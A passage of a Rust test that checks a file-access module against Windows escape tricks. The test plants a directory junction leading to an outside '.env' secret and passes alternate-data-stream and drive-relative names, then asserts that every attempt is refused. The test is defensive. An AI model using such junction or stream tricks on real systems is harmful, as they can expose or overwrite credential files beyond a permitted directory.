        let (root, outside) = (dir.path().join("root"), dir.path().join("outside"));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join(".env"), "secret").unwrap();
        // A junction needs no privilege, so anyone can plant one.
        let made = std::process::Command::new(crate::platform::system_program("cmd.exe"))
            .arg("/c")
            .arg("mklink")
            .arg("/J")
            .arg(root.join("config"))
            .arg(&outside)
            .output()
            .unwrap();
        assert!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
        assert!(held::read(&root, "config/.env").unwrap_err().contains("symbolic link"));
        assert!(held::create(&root, "config/.new", 0o600, b"x").unwrap_err().contains("symbolic link"));
        assert!(!outside.join(".new").exists());
        // A junction where the file should be is no file either.
        assert!(held::read(&root, "config").is_err());
        // Streams and drive-relative names are refused before anything is opened.
        std::fs::write(root.join(".env"), "mine").unwrap();
        assert!(held::read(&root, ".env:hidden").unwrap_err().contains("bad name"));
        assert!(held::create(&root, ".env:hidden", 0o600, b"x").unwrap_err().contains("bad name"));
        assert!(held::read(&root, "C:.env").is_err());
        assert_eq!(std::fs::read_to_string(outside.join(".env")).unwrap(), "secret");
    }
}
